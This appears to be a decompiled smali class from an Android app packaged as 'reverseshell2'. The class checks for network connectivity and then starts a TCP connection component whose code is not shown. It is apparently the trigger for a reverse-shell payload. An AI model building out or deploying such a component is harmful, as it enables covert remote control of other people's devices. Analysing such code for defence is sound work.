.class public Lcom/example/reverseshell2/jumper;
.super Ljava/lang/Object;
.source "jumper.java"


# instance fields
.field private final context:Landroid/content/Context;

.field private final ui:Landroid/os/Handler;


# direct methods
.method public static synthetic $r8$lambda$LlXSKF6Ka1CbBK0IJeUQraitInY(Lcom/example/reverseshell2/jumper;)V
    .locals 0

    invoke-direct {p0}, Lcom/example/reverseshell2/jumper;->lambda$init$0()V

    return-void
.end method

.method public constructor <init>(Landroid/content/Context;)V
    .locals 2

    .line 15
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    .line 13
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/example/reverseshell2/jumper;->ui:Landroid/os/Handler;

    .line 16
    iput-object p1, p0, Lcom/example/reverseshell2/jumper;->context:Landroid/content/Context;

    return-void
.end method

.method private isConnected()Z
    .locals 4

    .line 27
    iget-object v0, p0, Lcom/example/reverseshell2/jumper;->context:Landroid/content/Context;

    const-string v1, "connectivity"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    const/4 v1, 0x0

    if-nez v0, :cond_0

    return v1

    .line 31
    :cond_0
    invoke-virtual {v0}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;

    move-result-object v2

    if-nez v2, :cond_1

    return v1

    .line 35
    :cond_1
    invoke-virtual {v0, v2}, Landroid/net/ConnectivityManager;->getNetworkCapabilities(Landroid/net/Network;)Landroid/net/NetworkCapabilities;

    move-result-object v0

    if-eqz v0, :cond_3

    const/4 v2, 0x1

    .line 36
    invoke-virtual {v0, v2}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v3

    if-nez v3, :cond_2

    .line 37
    invoke-virtual {v0, v1}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v3

    if-nez v3, :cond_2

    const/4 v3, 0x3

    .line 38
    invoke-virtual {v0, v3}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v0

    if-eqz v0, :cond_3

    :cond_2
    return v2

    :cond_3
    return v1
.end method

.method private synthetic lambda$init$0()V
    .locals 2

    .line 23
    new-instance v0, Lcom/example/reverseshell2/tcpConnection;

    iget-object v1, p0, Lcom/example/reverseshell2/jumper;->context:Landroid/content/Context;

    invoke-direct {v0, v1}, Lcom/example/reverseshell2/tcpConnection;-><init>(Landroid/content/Context;)V

    invoke-virtual {v0}, Lcom/example/reverseshell2/tcpConnection;->start()V

    return-void
.end method


# virtual methods
.method public init()V
    .locals 2

    .line 20
    invoke-direct {p0}, Lcom/example/reverseshell2/jumper;->isConnected()Z

    move-result v0

    if-nez v0, :cond_0

    return-void

    .line 23
    :cond_0
    iget-object v0, p0, Lcom/example/reverseshell2/jumper;->ui:Landroid/os/Handler;

    new-instance v1, Lcom/example/reverseshell2/jumper$$ExternalSyntheticLambda0;

    invoke-direct {v1, p0}, Lcom/example/reverseshell2/jumper$$ExternalSyntheticLambda0;-><init>(Lcom/example/reverseshell2/jumper;)V

    invoke-virtual {v0, v1}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    return-void
.end method
